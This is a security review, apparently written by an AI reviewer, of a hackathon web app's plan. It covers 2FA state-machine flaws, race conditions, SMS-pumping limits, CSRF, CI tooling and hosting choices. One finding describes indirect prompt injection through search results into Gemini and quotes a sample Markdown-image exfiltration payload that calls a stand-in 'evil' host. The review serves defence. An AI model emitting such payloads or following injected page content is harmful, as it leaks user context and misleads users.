# 001 Council Review — gemini-4-neon

Review of `001_SECURE_FOUNDATION.md` for hackathon constraints (Aikido, Vonage Verify v2 backend, Gradium, Tavily, ClickHouse, Gemini, CodeRabbit, public repo, days-not-weeks budget).

## Findings

| Severity | Section | Problem | Smallest fix |
|---|---|---|---|
| **blocker** | B2, B3, B6 | **2FA bypass via `password_ok` enrolment.** Allowing `password_ok` on all 2FA routes lets an attacker with a stolen password call `/api/2fa/enroll` with their own phone and overwrite the victim's 2FA. | Split pre-full states into `enroll_required` (`mfa_enabled=false`) and `mfa_pending` (`mfa_enabled=true`). Gate `/api/2fa/enroll*` to `enroll_required`, or `full` + 5-min step-up for phone changes. |
| **blocker** | B3, B4, B5 | **Challenge confusion & TOCTOU races.** Storing only `request_id` + counters without binding purpose/session/phone allows cross-purpose replay and phone-swap races; non-atomic checks let parallel requests beat the 5-try cap or reuse a recovery code. | Add `mfa_challenges(user_id, session_id, purpose, target_phone, vonage_request_id, attempts, status, expires_at)`. Use atomic SQL `UPDATE ... WHERE attempts<5 AND status='pending' RETURNING *` and `UPDATE recovery_codes SET used_at=now() WHERE ... AND used_at IS NULL RETURNING id`. |
| **blocker** | B4, Baseline, D1 | **Spoofable IP limits & RAM-only SMS caps.** Trusting leftmost `X-Forwarded-For` behind Fly/Railway bypasses IP limits; RAM counters wipe on deploy; open signup + EU allowlist enables multi-account SMS pumping and single-phone bombing. | Read only the edge header (`Fly-Client-IP` / trusted proxy hop). Persist 2FA start limits, per-phone HMAC limits, and a **global daily SMS cap** (e.g. 100/day) in Postgres. Restrict via `libphonenumber-js/max` (mobile/fixed-line) + tight country list (`DE` + demo countries). |
| **blocker** | Baseline, R1 | **Unverified Aikido / GitHub SCA support for `bun.lock`.** Bun canary's `bun.lock` may fail to parse in Aikido SCA or `dependency-review-action`, causing 0-dep scans or broken CI on the primary prize path. | Make Aikido + GitHub Dependency Graph + `bun.lock` verification the #1 R1 gate. If unsupported, use `pnpm` or export a CycloneDX SBOM for Aikido. |
| **blocker** | W1–W4, D1 | **Missing `Dockerfile` owner, `bun.lock` collisions & circular W3/W4 dependency.** D1(b) needs a hardened `Dockerfile` (Aikido-scored) with no owner; parallel W1–W3 worktrees collide on root `bun.lock`; W2 claims headers while W3 serves the SPA; W3 (`B7`) needs W4's ClickHouse client (`C4`); Tasks 7–8 connect CodeRabbit/Aikido *after* PRs land. | Assign `Dockerfile` + HTTP headers to W3; have W3 export an `AuditSink` interface W4 implements; open the public repo + connect CodeRabbit/Aikido right after W1; parallelize W2/W3b/W4 only after shared skeleton + lockfile land. |
| **should** | B5 | **Argon2id on 10 recovery codes = CPU DoS + missing flow.** Checking 10 Argon2id hashes per request exhausts single-container CPU; recovery endpoint and post-recovery state are undefined. | Use ≥80-bit CSPRNG codes (16-char base32) stored as keyed `HMAC-SHA256(pepper, code)` for O(1) lookup; add `POST /api/2fa/recover` with 5-attempt lockout. |
| **should** | B1, B2, B6 | **Signup enumeration, unpinned CSRF `Origin` & lingering sessions.** B1 omits signup enumeration/email normalization; B2 doesn't pin `Origin` to `APP_ORIGIN` (bodyless `POST /logout` trips strict JSON checks); B6 keeps sibling sessions alive on password/phone change. | Lowercase/trim emails; enforce `Origin === APP_ORIGIN` on mutations (reject missing `Origin` unless `Sec-Fetch-Site: same-origin`); revoke other sessions on password/phone change; rate-limit signup. |
| **should** | Baseline, D1 | **Missing Aikido high-signal controls.** Auth/2FA APIs lack `Cache-Control: no-store` (ASVS V8 / 3.06-14); no `Dockerfile` hardening (`USER bun`, digest pin, prod-only multi-stage, `.dockerignore`); no live DAST scan. | Add `Cache-Control: no-store` on `/api/*`; ship a hardened non-root `Dockerfile`; run Aikido DAST (or ZAP baseline) on the deployed URL and log fixes. |
| **should** | C3 | **Gradium token abuse & WS-proxy CSWSH/DoS.** Unthrottled minting drains quota; if Gradium needs a WS proxy, browsers skip CORS on upgrades and open sockets drain upstream minutes. | Gate minting/WS upgrade behind `requireFull` + per-user rate limit; check `Origin === APP_ORIGIN` on upgrade; cap 1–2 sockets/user, 64 KB frames, 10-min TTL; pin exact `wss://` host in CSP `connect-src`. |
| **should** | C1, C2 | **Gemini + Tavily indirect prompt injection.** Zod checks shape, not safety: malicious Tavily pages can inject `javascript:`/phishing URLs or Markdown images (`![x](https://evil/?leak=...)`) to exfiltrate context. | Separate `systemInstruction` from `<untrusted_search_result>` blocks; allow only `https:` URLs (ideally subset of Tavily URLs); ban raw HTML and external Markdown images (`img-src 'self'`); cap `maxOutputTokens` + per-user limits. |
| **should** | C4 | **ClickHouse IPv4 `/64` bug, 90d IP retention & fail-closed risk.** IPv4 has no `/64`, and static IPv4 HMAC is reversible/linkable for 90d (violating tendigo's 30d IP cap); ClickHouse errors could break login; `/api/health/integrations` behind generic auth lets any user burn quotas. | Normalize IPv4 `/24`, IPv6 `/64` with daily-rotating HMAC salt; use typed `JSONEachRow` inserts, least-privilege DB user, and fail-open bounded queue; restrict `/api/health/integrations` to admin/allowlist with 60s cached non-billable probes. |
| **should** | B4 | **Client-controlled Vonage `channel` & JWT hygiene.** Passing client `{channel}` directly into Vonage `workflow` or auto-falling back to voice invites toll abuse; static JWTs over-expose. | Server-allowlist `channel: 'sms' \| 'voice'` (voice on explicit retry only); mint 60s RS256 Vonage JWTs per request with unique `jti`. |
| **nit** | Baseline, A-web | **Unnecessary CSP hashes, `__Host-` test trap & `minimumReleaseAge`.** Vite module scripts work with `script-src 'self'`; `__Host-sid` drops on `http://127.0.0.1`; `minimumReleaseAge=3d` can block canary pins. | Use `script-src 'self'` (no inline scripts); test on `http://localhost` (or `COOKIE_SECURE=false` only under `NODE_ENV=test`); verify pinned package ages in R1. |
| **nit** | B2 | **Session write amplification & phone PII leak.** Updating `last_seen_at` on every `GET` hammers Neon; returning full E.164 in `/api/me` leaks PII. | Throttle `last_seen_at` writes (>60s); return masked phone (`+49•••••89`). |

## Hackathon Cut List

| Over-engineered item | Cut/trim reason | Keep instead |
|---|---|---|
| 9 PR checks (gitleaks, Semgrep, Trivy, `bun audit`, CodeQL, dep-review, Scorecard, Aikido, CodeRabbit) | CodeQL adds 5–10 min/PR; Scorecard scores low on new repos, hurting jury optics. | **Aikido + gitleaks + Semgrep + `bun audit` + CodeRabbit** on PRs; drop Scorecard & PR-blocking CodeQL. |
| Planted-violation drills per scanner + `gates.md` + budget drill | Burns hours; risks committing test secrets to public history. | One unit test for `dist/` secret-grep + real Aikido/CI runs. |
| 4-agent review tribunal per PR | Too slow on docs/stubs. | Full council on **W3 (auth/2FA)** only; CodeRabbit + Aikido on W1/W2/W4. |
| 4 separate security docs | Judges read one sharp doc. | Single `docs/SECURITY_ARCHITECTURE.md` (threat model + controls + Aikido table). |
| Brotli budget script + dual `RENDERER` switch | High debug risk on Vite 8 / Redact 0.3.1 for zero security score. | Keep only brief-mandated stack items; cut custom budget script if tight. |

## Decisions (D1–D4)

| Decision | Pick | Reason |
|---|---|---|
| **D1 Hosting** | **(b) Fly.io** (or Railway) single Bun container | Same-origin SPA+API, single header layer, explicit `Fly-Client-IP`, EU `fra` region, and WebSocket proxy support for Gradium (impossible on Vercel Functions). |
| **D2 Public repo** | **After W1 minimal CI** (before W2–W4) | Activates push protection, CodeRabbit, and Aikido on every feature PR for a clean public audit trail. |
| **D3 HIBP check** | **Yes** (k-anonymity + `Add-Padding: true`, 2s timeout, fail-open) | ~25 LOC, meets NIST 800-63B / ASVS V2, strong jury signal, zero outage risk. |
| **D4 2FA channels** | **SMS + explicit voice fallback** | WhatsApp needs Meta Business verification and Silent Auth breaks on Wi-Fi/laptop demos; SMS + voice works live. |

## Top 5 Changes

1. **Fix the 2FA state machine & challenge table (B2–B6):** Split `enroll_required` vs `mfa_pending`, bind `mfa_challenges` to `(user_id, session_id, purpose, target_phone)`, make attempt/recovery checks atomic SQL, and hash recovery codes with keyed HMAC-SHA256.
2. **Persist IP & SMS-pumping controls in Postgres (B3–B4):** Trust only the Fly/Railway edge IP header, store 2FA/per-phone limits plus a global daily SMS cap in Neon, and tighten phone-type/country allowlists.
3. **Verify `bun.lock` + Aikido in R1 & close Aikido gaps:** Confirm Aikido parses `bun.lock`, assign a hardened non-root `Dockerfile` and `Cache-Control: no-store` to W3, and run live DAST on the deployed URL.
4. **Re-sequence workstreams & open the repo earlier:** `R1 → Root skeleton + W1 (slimmed CI) → Public repo + CodeRabbit/Aikido → W3a (shared contracts, DB schema, AuditSink) → parallel W2 / W3b / W4`.
5. **Cut CI & review ceremony:** Drop PR-blocking CodeQL, Scorecard badge, planted-violation drills, and 4-doc sprawl; reserve full council review for W3.
